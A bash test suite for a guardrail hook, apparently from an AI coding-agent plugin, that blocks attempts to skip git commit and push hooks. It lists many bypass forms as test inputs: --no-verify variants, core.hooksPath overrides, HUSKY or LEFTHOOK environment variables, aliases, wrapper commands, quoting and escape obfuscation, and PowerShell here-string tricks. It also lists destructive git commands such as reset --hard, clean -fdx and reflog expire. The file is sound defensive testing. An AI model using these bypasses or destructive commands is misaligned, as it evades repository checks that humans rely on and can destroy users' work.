#!/usr/bin/env bash

set -uo pipefail

HOOK_DIR="$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)"
HOOK="$HOOK_DIR/block-no-verify.sh"
TEST_TMPDIR="$(mktemp -d)"
trap 'rm -rf "$TEST_TMPDIR"' EXIT

# shellcheck source=guardrails-test-helpers.sh
source "$HOOK_DIR/guardrails-test-helpers.sh"

GUARD_UNDER_TEST="$HOOK"

run() {
  local label="$1" command="$2" expected="$3"
  shift 3
  expect "$label" "$expected" --command "$command" -- "$@"
}

run "git commit --no-verify (blocked)" "git commit --no-verify -m test" 2
run "git commit -n (blocked)" "git commit -n -m test" 2
run "cd foo && git commit --no-verify (compound, blocked)" "cd foo && git commit --no-verify -m test" 2
run "git commit -m test (allowed)" "git commit -m test" 0
# shellcheck disable=SC2016  # the commands are shell text the guard reads, never expanded here
{
  run "git bound to a variable: commit --no-verify (blocked)" 'G=git; $G commit --no-verify -m test' 2
  run "a command substitution as git: commit --no-verify (blocked)" '"$(which git)" commit --no-verify -m test' 2
  run "an unbound variable as git: commit --no-verify (blocked)" '$G commit --no-verify -m test' 2
  run "/usr/bin/git commit --no-verify (blocked)" '/usr/bin/git commit --no-verify -m test' 2
  run "an unbound variable as git: commit -m test (allowed)" '$G commit -m test' 0
}
run "git push --no-verify (blocked)" "git push --no-verify" 2
run "quoted --no-verify prose (allowed)" 'echo "git commit --no-verify is banned"' 0
run "echo git commit --no-verify (git as arg, allowed)" 'echo git commit --no-verify' 0

run "git -c core.hooksPath=/dev/null commit (blocked)" "git -c core.hooksPath=/dev/null commit -m test" 2
run "git -c core.hookspath=/dev/null push (blocked)" "git -c core.hookspath=/dev/null push" 2
run "git commit -m core.hooksPath=/tmp (message literal, allowed)" \
  "git commit -m 'core.hooksPath=/tmp'" 0
run "cd foo && git -c core.hooksPath commit (compound, blocked)" "cd foo && git -c core.hooksPath=/dev/null commit -m test" 2
run "quoted core.hooksPath prose (allowed)" 'echo "git -c core.hooksPath=/dev/null commit"' 0

run "git commit \"--no-verify\" (quoted flag, blocked)" \
  'git commit "--no-verify" -m test' 2
run "git commit --no-ver'ify' (partial-quote flag, blocked)" \
  "git commit --no-ver'ify' -m test" 2
run "git commit \"-n\" (quoted short flag, blocked)" \
  'git commit "-n" -m test' 2
run "git commit --no-\\verify (escaped flag, blocked)" \
  'git commit --no-\verify -m test' 2
run "\"git\" commit --no-verify (quoted executable, blocked)" \
  '"git" commit --no-verify -m test' 2
run "git \"commit\" --no-verify (quoted subcommand, blocked)" \
  'git "commit" --no-verify -m test' 2
run "g'i't commit --no-verify (split-quoted executable, blocked)" \
  "g'i't commit --no-verify -m test" 2
run "git -c \"core.hooksPath=…\" commit (quoted config, blocked)" \
  'git -c "core.hooksPath=/dev/null" commit -m test' 2
run "\"git\" -c core.hooksPath=… commit (quoted exec + config, blocked)" \
  '"git" -c core.hooksPath=/dev/null commit -m test' 2
run "git -c 'core.hooksPath=…' push (single-quoted config, blocked)" \
  "git -c 'core.hooksPath=/dev/null' push" 2

run "echo \"git commit --no-verify\" (quoted arg, allowed)" \
  'echo "git commit --no-verify"' 0
run "echo 'use git commit --no-verify never' (quoted arg, allowed)" \
  "echo 'use git commit --no-verify never'" 0
run "echo \"a && git commit --no-verify\" (operator in quotes, allowed)" \
  'echo "a && git commit --no-verify"' 0
run "\"git commit\" --no-verify (command-not-found form, allowed)" \
  '"git commit" --no-verify -m test' 0
run "git commit -m \"explain --no-verify\" (flag in message value, allowed)" \
  'git commit -m "explain --no-verify"' 0

run "git -C . commit --no-verify (arg-consuming -C, blocked)" \
  'git -C . commit --no-verify -m test' 2
run "git --git-dir=/x commit --no-verify (=-form global, blocked)" \
  'git --git-dir=/x commit --no-verify -m test' 2
run "git --work-tree /tmp commit --no-verify (two-word global, blocked)" \
  'git --work-tree /tmp commit --no-verify -m test' 2
run "git -C . -c core.hooksPath=/dev/null push (blocked)" \
  'git -C . -c core.hooksPath=/dev/null push' 2

run "git commit -nm msg (n before arg-taking m, blocked)" \
  'git commit -nm msg' 2
run "git commit -vn (n after non-arg short, blocked)" \
  'git commit -vn -m test' 2
run "git commit -mn (m takes value 'n', allowed)" \
  'git commit -mn' 0
run "git commit -am fix (no n-flag, allowed)" \
  'git commit -am fix' 0

run "env -i git commit --no-verify (env + option, blocked)" \
  'env -i git commit --no-verify -m test' 2
run "nice git commit --no-verify (blocked)" \
  'nice git commit --no-verify -m test' 2
run "timeout 5 git commit --no-verify (positional-arg wrapper, blocked)" \
  'timeout 5 git commit --no-verify -m test' 2
run "timeout -s KILL 5 git commit --no-verify (option + duration, blocked)" \
  'timeout -s KILL 5 git commit --no-verify -m test' 2
run "command git commit --no-verify (builtin prefix, blocked)" \
  'command git commit --no-verify -m test' 2
run "if git commit --no-verify (shell keyword prefix, blocked)" \
  'if git commit --no-verify -m test; then echo ok; fi' 2
run "sudo -u x git commit --no-verify (wrapper option, blocked)" \
  'sudo -u x git commit --no-verify -m test' 2
run "nice -n 10 git commit --no-verify (nice -n option, blocked)" \
  'nice -n 10 git commit --no-verify -m test' 2
run "time -p git commit --no-verify (time -p option, blocked)" \
  'time -p git commit --no-verify -m test' 2
run "git commit -m --no-verify (message value, allowed)" \
  'git commit -m --no-verify' 0
run "git commit -m 'LEFTHOOK=0' (message literal, allowed)" \
  "git commit -m 'LEFTHOOK=0'" 0
run "env -S 'git commit --no-verify' (split-string operand, blocked)" \
  "env -S 'git commit --no-verify -m test'" 2
run "env -S'git commit --no-verify' (attached split-string, blocked)" \
  "env -S'git commit --no-verify -m test'" 2
run "env --split-string='git commit --no-verify' (long form, blocked)" \
  "env --split-string='git commit --no-verify -m test'" 2
run "eval git commit --no-verify (eval prefix, blocked)" \
  'eval git commit --no-verify -m test' 2
run "env -S 'ls -la' (split-string non-git, allowed)" \
  "env -S 'ls -la'" 0

run "wsl git commit --no-verify (default-shell command line, blocked)" \
  'wsl git commit --no-verify -m x' 2
run "wsl.exe -e git commit --no-verify (exec argv, blocked)" \
  'wsl.exe -e git commit --no-verify -m x' 2
run "wsl -d Ubuntu -u root -- git push --no-verify (run options + --, blocked)" \
  'wsl -d Ubuntu -u root -- git push --no-verify' 2
run "wsl -e bash -c 'git commit --no-verify' (nested shell, blocked)" \
  "wsl -e bash -c 'git commit --no-verify -m x'" 2
run "wsl -e git commit -m '--no-verify' (exec keeps the message one word, allowed)" \
  "wsl -e git commit -m '--no-verify'" 0
run "wsl git commit -m x (allowed)" 'wsl git commit -m x' 0
run "wsl --list --verbose (management verb, allowed)" 'wsl --list --verbose' 0

case "${OSTYPE:-}" in
  msys* | cygwin* | win32) exp_win=2 ;;
  *) exp_win=0 ;;
esac
run "GIT commit --no-verify (uppercase exec, OS-gated)" \
  'GIT commit --no-verify -m test' "$exp_win"
run "git.exe commit --no-verify (.exe strip, every OS: WSL runs git.exe)" \
  'git.exe commit --no-verify -m test' 2

run "git commit \$'--no-verify' (ANSI-C plain, blocked)" \
  "git commit \$'--no-verify' -m test" 2
run "git commit \$'\\x2d\\x2dno-verify' (ANSI-C hex, blocked)" \
  "git commit \$'\\x2d\\x2dno-verify' -m test" 2
lc_cmd=$(printf 'git commit --no-\\\nverify -m test')
run "git commit --no-<backslash-newline>verify (continuation, blocked)" \
  "$lc_cmd" 2

long_cmd="echo $(printf 'a%.0s' {1..20000})"
run "command over the parse cap (fail-closed, blocked)" \
  "$long_cmd" 2

run "LEFTHOOK=0 git commit (blocked)" "LEFTHOOK=0 git commit -m test" 2
run "LEFTHOOK=false git push (blocked)" "LEFTHOOK=false git push" 2
run "LEFTHOOK=FALSE git commit (blocked, uppercase)" "LEFTHOOK=FALSE git commit -m test" 2
run "LEFTHOOK=False git push (blocked, mixed case)" "LEFTHOOK=False git push origin main" 2
run "LEFTHOOK_SUFFIX=false git push (blocked, suffix var)" "LEFTHOOK_VERIFY_GATE_ENABLED=false git push" 2
run "cd foo && LEFTHOOK=0 git commit (compound, blocked)" "cd foo && LEFTHOOK=0 git commit -m test" 2

run "LEFTHOOK=0 echo foo (not git, allowed)" "LEFTHOOK=0 echo foo" 0

run "HUSKY=0 git commit (default set, blocked)" "HUSKY=0 git commit -m test" 2
run "HUSKY=false git push (default set, blocked)" "HUSKY=false git push" 2
run "PRE_COMMIT=0 git commit (default set, blocked)" "PRE_COMMIT=0 git commit -m test" 2
run "SIMPLE_GIT_HOOKS=false git commit (default set, blocked)" "SIMPLE_GIT_HOOKS=false git commit -m test" 2
run "UNKNOWNMGR=0 git commit (not in set, allowed)" "UNKNOWNMGR=0 git commit -m test" 0

run "custom prefix blocks its manager" "MYHOOKS=0 git commit -m test" 2 \
  CLAUDE_PLUGIN_OPTION_BLOCK_NO_VERIFY_HOOK_MANAGER_PREFIXES="myhooks"
run "custom set replaces the default (lefthook now allowed)" "LEFTHOOK=0 git commit -m test" 0 \
  CLAUDE_PLUGIN_OPTION_BLOCK_NO_VERIFY_HOOK_MANAGER_PREFIXES="myhooks"
run "regex metachars in a prefix value are sanitized, not injected" "MYHOOKS=0 git commit -m test" 2 \
  CLAUDE_PLUGIN_OPTION_BLOCK_NO_VERIFY_HOOK_MANAGER_PREFIXES="my.*hooks,myhooks"
run "LEFTHOOK=false ls (not git, allowed)" "LEFTHOOK=false ls" 0
run "LEFTHOOK=1 git commit (truthy value, allowed)" "LEFTHOOK=1 git commit -m test" 0
run "LEFTHOOK=true git push (truthy value, allowed)" "LEFTHOOK=true git push" 0

run "git status (read-only, allowed)" "git status" 0
run "empty command (allowed)" "" 0
run "git push (no env-var, allowed)" "git push" 0

run "kill switch off → no-op despite --no-verify" "git commit --no-verify -m test" 0 \
  CLAUDE_PLUGIN_OPTION_BLOCK_NO_VERIFY_ENABLED=false

TEL="$(mktemp "$TEST_TMPDIR/tmp.XXXXXXXXXX")"
SINK="$(make_sink "cat >\"$TEL\"")"
env HOOK_TELEMETRY_SINK="$SINK" CLAUDE_PROJECT_DIR="$TEST_TMPDIR" \
  bash "$HOOK" <<<"$(command_json 'git commit --no-verify -m test')" >/dev/null 2>&1 || true
if wait_for_sink "$TEL"; then
  assert_contains "telemetry: hook id" "$(jq -r '.hook' "$TEL")" "block-no-verify"
  assert_contains "telemetry: status blocked" "$(jq -r '.status' "$TEL")" "blocked"
  assert_contains "telemetry: subject Bash:git" "$(jq -r '.data.subject' "$TEL")" "Bash:git"
  assert_contains "telemetry: form no-verify" "$(jq -r '.data.form' "$TEL")" "no-verify"
else
  bad "telemetry: no envelope written on block"
fi

run_pwsh() {
  local label="$1" command="$2" expected="$3"
  shift 3
  expect "$label" "$expected" --tool PowerShell --command "$command" -- "$@"
}
run_pwsh "PS: git commit --no-verify (blocked — the proven bypass)" "git commit --no-verify -m x" 2
run_pwsh "PS: git commit -n (blocked)" "git commit -n -m x" 2
run_pwsh "PS: git push --no-verify (blocked)" "git push --no-verify" 2
run_pwsh "PS: canonical here-string | git commit -F - (allowed)" \
  "$(printf '%s\n%s\n%s' "@'" "fix: x" "'@ | git commit -F -")" 0
run_pwsh "PS: git commit -m here-string (allowed here — noncanonical's concern, no bypass)" \
  "$(printf '%s\n%s\n%s' "git commit -m @'" "msg" "'@")" 0
run_pwsh "PS: git status (allowed)" "git status" 0
run_pwsh "PS: wsl git commit --no-verify (launcher sink, blocked — #4242)" \
  "wsl git commit --no-verify -m x" 2
run_pwsh "PS: wsl echo hi (git-free launcher, allowed)" "wsl echo hi" 0
run_pwsh "PS: backtick-continued commit (fail-closed block)" \
  "$(printf 'git commit `\n --no-verify')" 2
run_pwsh "PS: unbalanced here-string hiding --no-verify (fail-closed block)" \
  "$(printf '%s\n%s\n%s' "@'" "body" "'X | git commit --no-verify")" 2
run_pwsh "PS: brace-grouped commit --no-verify (fail-closed block)" \
  "& { git commit --no-verify }" 2
run_pwsh "PS: git commit -m expandable here-string carrying a subexpression (fail-closed block)" \
  "$(printf '%s\n%s\n%s' "git commit -m @\"" "msg \$(Get-Date)" "\"@")" 2
run_pwsh "PS: expandable here-string body running read-only git (fail-closed block)" \
  "$(printf '%s\n%s\n%s' "Write-Output @\"" "\$(git status)" "\"@")" 2
run_pwsh "PS: expandable body with a non-git subexpression (fail-closed block, no token)" \
  "$(printf '%s\n%s\n%s' "Write-Output @\"" "Built \$(Get-Date)" "\"@")" 2
run_pwsh "PS: LEFTHOOK=0 git commit (env bypass, blocked)" "LEFTHOOK=0 git commit -m x" 2

run_pwsh "PS: --no-verify recovered from behind a commented opener (blocked)" \
  "$(printf '%s\n%s\n%s' "Write-Output x # @\"" "git commit --no-verify -m x" "\"@ fine\"")" 2
run_pwsh "PS: the @' spelling of the commented opener (blocked)" \
  "$(printf '%s\n%s\n%s' "Write-Output x # @'" "git commit --no-verify -m x" "'@ fine'")" 2
run_pwsh "PS: CRLF-line-ended copy of the commented opener (blocked)" \
  "$(printf '%s\r\n%s\r\n%s' "Write-Output x # @\"" "git commit --no-verify -m x" "\"@ fine\"")" 2
run_pwsh "PS: an apostrophe inside a double-quoted string does not erase the # (blocked)" \
  "$(printf '%s\n%s\n%s' "Write-Host \"it's\" # don't \"x @\"" "git commit --no-verify -m x" "\"@\"")" 2
run_pwsh "PS: a # inside a quoted string before a real opener (blocked, accepted over-block)" \
  "$(printf '%s\n%s\n%s' "Write-Output \"#1\" @\"" "hello" "\"@")" 2
run_pwsh "PS: a here-string body containing a # (allowed)" \
  "$(printf '%s\n%s\n%s' "Write-Output @'" "release # 1" "'@")" 0
run_pwsh "PS: the canonical verbatim commit here-string (allowed)" \
  "$(printf '%s\n%s\n%s' "@'" "fix: subject" "'@ | git commit -F -")" 0
run_pwsh "PS: a trailing comment on an ordinary commit (allowed)" "git commit -m x # ok" 0

run_pwsh "PS: a quote on a confirmed opener prefix hiding --no-verify (blocked)" \
  "$(printf '%s\n%s\n%s' "Write-Output \"x\" @\"" "git commit --no-verify -m x" "\"@")" 2
run_pwsh "PS: a backslash on a confirmed opener prefix hiding --no-verify (blocked)" \
  "$(printf '%s\n%s\n%s' "Write-Output C:\\x @\"" "git commit --no-verify -m x" "\"@")" 2
run_pwsh "PS: a <# earlier than a confirmed opener hiding --no-verify (blocked)" \
  "$(printf '%s\n%s\n%s\n%s' "<# hi" "Write-Output @\"" "git commit --no-verify -m x" "\"@")" 2
run_pwsh "PS: shape 9 — a commented opener behind {} with no git (blocked, accepted over-block)" \
  "$(printf '%s\n%s\n%s' "Write-Output {x} # @\"" "hello" "\"@")" 2
run_pwsh "PS: a bare CR hiding git commit --no-verify (blocked)" \
  $'Write-Output hi\rgit commit --no-verify -m x' 2
run_pwsh "PS: CRLF canonical verbatim commit here-string (allowed)" \
  "$(printf '%s\r\n%s\r\n%s' "@'" "fix: subject" "'@ | git commit -F -")" 0
run_pwsh "PS #4683 shape 9: --no-verify behind commented opener and grouping (blocked)" \
  "$(printf '%s\n%s\n%s' "Write-Host {x} # @'" "git commit --no-verify -m x" "'@")" 2
run_pwsh "PS #4683 shape 2: --no-verify behind backslash-escaped quote opener (blocked)" \
  "$(printf '%s\n%s\n%s' 'Write-Output "\"a" @"' "git commit --no-verify -m x" '"@')" 2
run_pwsh "PS #4683 table bare CR hiding --no-verify (blocked)" \
  "$(printf 'Write-Output x\rgit commit --no-verify -m x')" 2
run_pwsh "PS #4683 A1: --no-verify behind mixed quotes and backslash (blocked)" \
  "$(printf '%s\n%s\n%s' "Write-Output \"a\\'b'\" c\" @\"" "git commit --no-verify -m x" '"@')" 2
run_pwsh "PS #4683 A2: --no-verify behind apostrophe-straddle opener (blocked)" \
  "$(printf '%s\n%s\n%s' "Write-Output \"a'b\" c'd @'" "git commit --no-verify -m x" "'@")" 2
run_pwsh "PS #4683 N1: --no-verify behind quote-then-opener (blocked)" \
  "$(printf '%s\n%s\n%s' "Write-Output \"a'\" '@'" "git commit --no-verify -m x" "'@")" 2
run_pwsh "PS #4683 B1: --no-verify behind backtick opener (blocked)" \
  "$(printf '%s\n%s\n%s' $'Write-Output `@\'' "'; git commit --no-verify -m x" "'@")" 2
run_pwsh "PS #4683 S5: --no-verify behind block-comment opener (blocked)" \
  "$(printf '%s\n%s\n%s\n%s\n%s' '<# x' "@'" '#>' "git commit --no-verify -m x" "'@")" 2
run_pwsh "PS #4683 N2: --no-verify behind orphan closer (blocked)" \
  "$(printf '%s\n%s\n%s\n%s' "Write-Output \"it's\" @'" "it's" "'@" "git commit --no-verify -m x")" 2

run_pwsh "PS: Invoke-Command ScriptBlock git reset --hard (fail-closed, no token)" \
  "Invoke-Command -ScriptBlock { git reset --hard }" 2
run_pwsh "PS: same probe with advertised sink token (allowed — #4252)" \
  "Invoke-Command -ScriptBlock { git reset --hard }" 0 \
  CLAUDE_PLUGIN_OPTION_BLOCK_DANGEROUS_GIT_ALLOW=ps-unparsable-special-construct
run_pwsh "PS: token blanks the group, visible --no-verify still blocked" \
  "Invoke-Command -ScriptBlock { git status }; git commit --no-verify -m x" 2 \
  CLAUDE_PLUGIN_OPTION_BLOCK_DANGEROUS_GIT_ALLOW=ps-unparsable-special-construct
expect "PS: no-progress sink under its token exhausts the budget (blocked)" 2 \
  --tool PowerShell --command "\$a=& 'git commit --no-verify -m x'" \
  -- CLAUDE_PLUGIN_OPTION_BLOCK_DANGEROUS_GIT_ALLOW=ps-unparsable-dynamic-invocation
assert_contains "PS: budget refusal names the five rounds" "$GUARD_ERR" "after five allowed sink shapes were set aside"
assert_contains "PS: budget refusal says no token clears it" "$GUARD_ERR" "No allow token clears this"
run_pwsh "PS: reset-hard token does not open the sink" \
  "Invoke-Command -ScriptBlock { git reset --hard }" 2 \
  CLAUDE_PLUGIN_OPTION_BLOCK_DANGEROUS_GIT_ALLOW=reset-hard
# shellcheck disable=SC2016
run_pwsh "PS: pwsh -File \$script (launcher sink, blocked)" \
  'pwsh -File $script' 2
# shellcheck disable=SC2016
run_pwsh "PS: pwsh -File \$script with launcher token (allowed — #4252)" \
  'pwsh -File $script' 0 \
  CLAUDE_PLUGIN_OPTION_BLOCK_DANGEROUS_GIT_ALLOW=ps-unparsable-launcher
run_pwsh "PS: expandable non-git body with herestring-subexpr token (allowed — #4252)" \
  "$(printf '%s\n%s\n%s' "Write-Output @\"" "Built \$(Get-Date)" "\"@")" 0 \
  CLAUDE_PLUGIN_OPTION_BLOCK_DANGEROUS_GIT_ALLOW=ps-unparsable-herestring-subexpr
expect "PS: sink denial names the advertised allow option" 2 \
  --tool PowerShell --command "Invoke-Command -ScriptBlock { git reset --hard }"
assert_contains "PS: sink denial names block_dangerous_git_allow" "$GUARD_ERR" \
  "False positive: the user adds"
assert_absent "PS: sink denial does not name the kill switch (a user lever)" "$GUARD_ERR" \
  "block_no_verify_enabled"

bt='`'
run_pwsh "PS: backtick inside subcommand (git com\`mit, blocked)" "git com${bt}mit --no-verify" 2
run_pwsh "PS: backtick inside push (git pu\`sh --force, blocked)" "git pu${bt}sh --force" 2
run_pwsh "PS: backtick inside git itself (g\`it com\`mit, blocked)" "g${bt}it com${bt}mit --no-verify" 2
run_pwsh "PS: quoted subcommand + subexpression decoy (blocked)" "git 'commit' --no-verify \$(whoami)" 2
run_pwsh "PS: quoted git command word (blocked via parser)" "& 'git' commit --no-verify" 2
run_pwsh "PS: non-git scriptblock (allowed)" "Get-Process | Where-Object { \$_.CPU -gt 5 }" 0
run_pwsh "PS: read-only git with scriptblock (allowed — #1415)" \
  "git fetch origin 2>&1 | ForEach-Object { \$_ | Select-Object -Last 5 }" 0
run_pwsh "PS: non-git subexpression (allowed)" "Write-Output \$(Get-Date)" 0

run_pwsh "PS env: \$env:LEFTHOOK=0; git commit (blocked)" "\$env:LEFTHOOK=0; git commit -m x" 2
run_pwsh "PS env: \$env:LEFTHOOK = '0' (spaced, quoted, blocked)" "\$env:LEFTHOOK = '0'; git commit -m x" 2
run_pwsh "PS env: \${env:LEFTHOOK}=0 (braced, blocked)" "\${env:LEFTHOOK}=0; git commit -m x" 2
run_pwsh "PS env: \$env:LEFTHOOK_VERIFY = \"false\" (suffix, blocked)" "\$env:LEFTHOOK_VERIFY = \"false\"; git commit -m x" 2
run_pwsh "PS env: \$env:husky=0 (case-folded, blocked)" "\$env:husky=0; git push" 2
run_pwsh "PS env: \$env:HUSKY=0; git push (blocked)" "\$env:HUSKY=0; git push" 2
run_pwsh "PS env: Set-Item env:HUSKY 0 (blocked)" "Set-Item env:HUSKY 0; git commit -m x" 2
run_pwsh "PS env: Set-Item env:LEFTHOOK 0 (blocked)" "Set-Item env:LEFTHOOK 0; git commit -m x" 2
run_pwsh "PS env: Set-Item -Path env:LEFTHOOK -Value 0 (blocked)" \
  "Set-Item -Path env:LEFTHOOK -Value 0; git commit -m x" 2
run_pwsh "PS env: Set-Item -Path 'env:LEFTHOOK' -Value '0' (quoted, blocked)" \
  "Set-Item -Path 'env:LEFTHOOK' -Value '0'; git commit -m x" 2
run_pwsh "PS env: si env:LEFTHOOK 0 (alias, blocked)" "si env:LEFTHOOK 0; git commit -m x" 2
run_pwsh "PS env: Set-Item -Value 0 -Path env:LEFTHOOK (reordered, blocked)" \
  "Set-Item -Value 0 -Path env:LEFTHOOK; git commit -m x" 2
run_pwsh "PS env: Set-Item -Value 0 env:LEFTHOOK (named value first, blocked)" \
  "Set-Item -Value 0 env:LEFTHOOK; git commit -m x" 2
run_pwsh "PS env: Set-Item env:LEFTHOOK -Value 0 -Force (blocked)" \
  "Set-Item env:LEFTHOOK -Value 0 -Force; git commit -m x" 2
run_pwsh "PS env: Set-Item -Path env:HUSKY -Value:0 (colon spelling, blocked)" \
  "Set-Item -Path env:HUSKY -Value:0; git commit -m x" 2
run_pwsh "PS env: Set-Item -Val 0 -Pa env:HUSKY (prefixes, blocked)" \
  "Set-Item -Val 0 -Pa env:HUSKY; git commit -m x" 2
run_pwsh "PS env: Set-Item -Value 1 -Path env:LEFTHOOK (reordered truthy, allowed)" \
  "Set-Item -Value 1 -Path env:LEFTHOOK; git commit -m x" 0
run_pwsh "PS env: Set-Item -Value 0 -Path env:OTHER (reordered unlisted, allowed)" \
  "Set-Item -Value 0 -Path env:OTHER; git commit -m x" 0
run_pwsh "PS env: SetEnvironmentVariable('LEFTHOOK','0') (blocked)" \
  "[Environment]::SetEnvironmentVariable('LEFTHOOK','0'); git commit -m x" 2
run_pwsh "PS env: custom prefix list is shared (blocked)" "\$env:MYHOOKS=0; git commit -m x" 2 \
  CLAUDE_PLUGIN_OPTION_BLOCK_NO_VERIFY_HOOK_MANAGER_PREFIXES="myhooks"
run_pwsh "PS env: custom set replaces the default (lefthook allowed)" "\$env:LEFTHOOK=0; git commit -m x" 0 \
  CLAUDE_PLUGIN_OPTION_BLOCK_NO_VERIFY_HOOK_MANAGER_PREFIXES="myhooks"
run_pwsh "PS env: \$env:LEFTHOOK=0; git status (no commit, allowed)" "\$env:LEFTHOOK=0; git status" 0
run_pwsh "PS env: \$env:LEFTHOOK=1; git commit (truthy, allowed)" "\$env:LEFTHOOK=1; git commit -m x" 0
run_pwsh "PS env: \$env:OTHER=0; git commit (unlisted variable, allowed)" "\$env:OTHER=0; git commit -m x" 0
run_pwsh "PS env: Set-Item env:LEFTHOOK 1 (truthy, allowed)" "Set-Item env:LEFTHOOK 1; git commit -m x" 0
run_pwsh "PS env: assignment quoted in a commit message (allowed)" \
  "git commit -m 'never set \$env:LEFTHOOK=0 or Set-Item env:HUSKY 0'" 0
run_pwsh "PS env: assignment quoted in a double-quoted message (allowed)" \
  "git commit -m \"never set \\\$env:LEFTHOOK=0\"" 0
run "\$env:LEFTHOOK=0 on the Bash tool is not a hook-manager assignment (allowed)" \
  "echo \$env:LEFTHOOK=0; git commit -m x" 0

while IFS='|' read -r label cmd want; do
  run "alias: $label" "$cmd" "$want"
  run_pwsh "PS alias: $label" "$cmd" "$want"
done <<'EOF'
commit -n via ; (blocked)|git config alias.c 'commit -n'; git c -m x|2
commit --no-verify via && (blocked)|git config alias.c 'commit --no-verify' && git c -m x|2
push --no-verify (blocked)|git config alias.p 'push --no-verify'; git p|2
shell alias body (blocked)|git config alias.c '!git commit -n'; git c -m x|2
user -n on a plain alias (blocked)|git config alias.c commit; git c -n -m x|2
user -n on a shell alias (blocked)|git config alias.c '!git commit'; git c -n -m x|2
alias of an alias (blocked)|git config alias.a 'commit -n'; git config alias.b a; git b -m x|2
--global definition (blocked)|git config --global alias.c 'commit -n'; git c -m x|2
hooksPath global before the alias (blocked)|git config alias.c commit; git -c core.hooksPath=/x c -m x|2
hook-manager env before the alias (blocked)|git config alias.c commit; LEFTHOOK=0 git c -m x|2
m consumes n (allowed)|git config alias.c 'commit -m n'; git c|0
definition alone (allowed)|git config alias.c 'commit -n'|0
benign alias (allowed)|git config alias.s status; git s|0
use before definition (allowed)|git c -m x; git config alias.c 'commit -n'|0
later definition wins (allowed)|git config alias.c 'commit -n'; git config alias.c commit; git c -m x|0
inline -c alias (blocked)|git -c alias.c='commit -n' c -m x|2
inline -c alias --no-verify push (blocked)|git -c alias.p='push --no-verify' p|2
inline -c shell alias (blocked)|git -c alias.c='!git commit -n' c -m x|2
inline -c alias of an alias (blocked)|git -c alias.a='commit -n' -c alias.b=a b -m x|2
inline -c alias .command spelling (blocked)|git -c alias.c.command='commit -n' c -m x|2
inline -c benign alias (allowed)|git -c alias.c=commit c -m x|0
inline -c alias loop terminates (allowed)|git -c alias.c=c c|0
--config-env alias fails closed (blocked)|git --config-env=alias.c=ALIASVAL c -m x|2
config --get after the definition (blocked)|git config alias.c 'commit -n'; git config --get alias.c commit; git c -m x|2
config --unset is not a definition (allowed)|git config --unset alias.c commit; git c -m x|0
config get subcommand is not a definition (allowed)|git config get alias.c commit; git c -m x|0
config set subcommand defines (blocked)|git config set alias.c 'commit -n'; git c -m x|2
alias loop terminates (allowed)|git config alias.c c; git c|0
EOF

run_pwsh "PS: git clean -fdx in scriptblock (destructive, blocked)" "& { git clean -fdx }" 2
run_pwsh "PS: git clean -fdx in a pipeline (destructive, blocked)" \
  "git clean -fdx | ForEach-Object { \$_ }" 2
run_pwsh "PS: git restore . in scriptblock (destructive, blocked)" "& { git restore . }" 2
run_pwsh "PS: git restore . in grouping (destructive, blocked)" "(git restore .)" 2
run_pwsh "PS: git add (index write, blocked)" "& { git add -A }" 2
run_pwsh "PS: git apply (working-tree write, blocked)" "& { git apply fix.diff }" 2
run_pwsh "PS: git bisect (moves HEAD, blocked)" "& { git bisect start }" 2
run_pwsh "PS: git branch -D (ref delete, blocked)" "& { git branch -D feature }" 2
run_pwsh "PS: git checkout-index -f (worktree overwrite, blocked)" "& { git checkout-index -a -f }" 2
run_pwsh "PS: git config --unset (config write, blocked)" "& { git config --unset core.hookspath }" 2
run_pwsh "PS: git filter-branch (history rewrite, blocked)" "& { git filter-branch --all }" 2
run_pwsh "PS: git gc --prune=now (object destruction, blocked)" "& { git gc --prune=now }" 2
run_pwsh "PS: git maintenance run (gc under another name, blocked)" \
  "& { git maintenance run --task=incremental-repack }" 2
run_pwsh "PS: git merge-file (overwrites operand, blocked)" "& { git merge-file a.txt base.txt b.txt }" 2
run_pwsh "PS: git mv (worktree+index move, blocked)" "& { git mv old.txt new.txt }" 2
run_pwsh "PS: git prune (object destruction, blocked)" "& { git prune --expire=now }" 2
run_pwsh "PS: git pull (merges into the worktree, blocked)" "& { git pull --rebase }" 2
run_pwsh "PS: git read-tree -u (index+worktree write, blocked)" "& { git read-tree -m -u HEAD }" 2
run_pwsh "PS: git reflog expire (destroys the recovery path, blocked)" \
  "& { git reflog expire --expire=now --all }" 2
run_pwsh "PS: git remote remove (remote config write, blocked)" "& { git remote remove origin }" 2
run_pwsh "PS: git repack -a -d (drops packs, blocked)" "& { git repack -a -d }" 2
run_pwsh "PS: git replace (rewrites object reads, blocked)" "& { git replace --delete abc1234 }" 2
run_pwsh "PS: git rerere forget (resolution-cache write, blocked)" "& { git rerere forget src/a.txt }" 2
run_pwsh "PS: git rm -f (tracked-file delete, blocked)" "& { git rm -f secrets.txt }" 2
run_pwsh "PS: git sparse-checkout set (removes worktree files, blocked)" \
  "& { git sparse-checkout set docs }" 2
run_pwsh "PS: git submodule deinit -f (discards submodule work, blocked)" \
  "& { git submodule deinit -f . }" 2
run_pwsh "PS: git subtree split (merges and commits, blocked)" "& { git subtree split --prefix=lib }" 2
run_pwsh "PS: git switch -f (checkout's replacement, blocked)" "& { git switch -f main }" 2
run_pwsh "PS: git symbolic-ref (repoints HEAD, blocked)" \
  "& { git symbolic-ref HEAD refs/heads/other }" 2
run_pwsh "PS: git update-index (index write, blocked)" "& { git update-index --force-remove a.txt }" 2
run_pwsh "PS: git update-ref -d (ref delete, blocked)" "& { git update-ref -d refs/heads/main }" 2

run_pwsh "PS: git commit-graph write (admin-state write, not 'commit', blocked)" \
  "& { git commit-graph write --reachable }" 2
run_pwsh "PS: git fast-import (bulk ref force-update, blocked)" "& { git fast-import --force }" 2
run_pwsh "PS: git merge-index (worktree write, not 'merge', blocked)" \
  "& { git merge-index myprog -a }" 2
run_pwsh "PS: git merge-one-file (worktree write, not 'merge', blocked)" \
  "& { git merge-one-file }" 2
run_pwsh "PS: git mergetool (writes resolved files, blocked)" "& { git mergetool --tool=vimdiff }" 2
run_pwsh "PS: git multi-pack-index (object-store admin write, blocked)" \
  "& { git multi-pack-index write }" 2
run_pwsh "PS: git update-server-info (admin-state write, blocked)" \
  "& { git update-server-info -f }" 2
run_pwsh "PS: git credential-store (writes credentials to disk, not 'credential', blocked)" \
  "& { git credential-store store }" 2
run_pwsh "PS: git credential-cache (manages the cache daemon, not 'credential', blocked)" \
  "& { git credential-cache exit }" 2

run_pwsh "PS: git citool (graphical git-commit, blocked)" "& { git citool }" 2
run_pwsh "PS: git gui (commit frontend, blocked)" "& { git gui }" 2
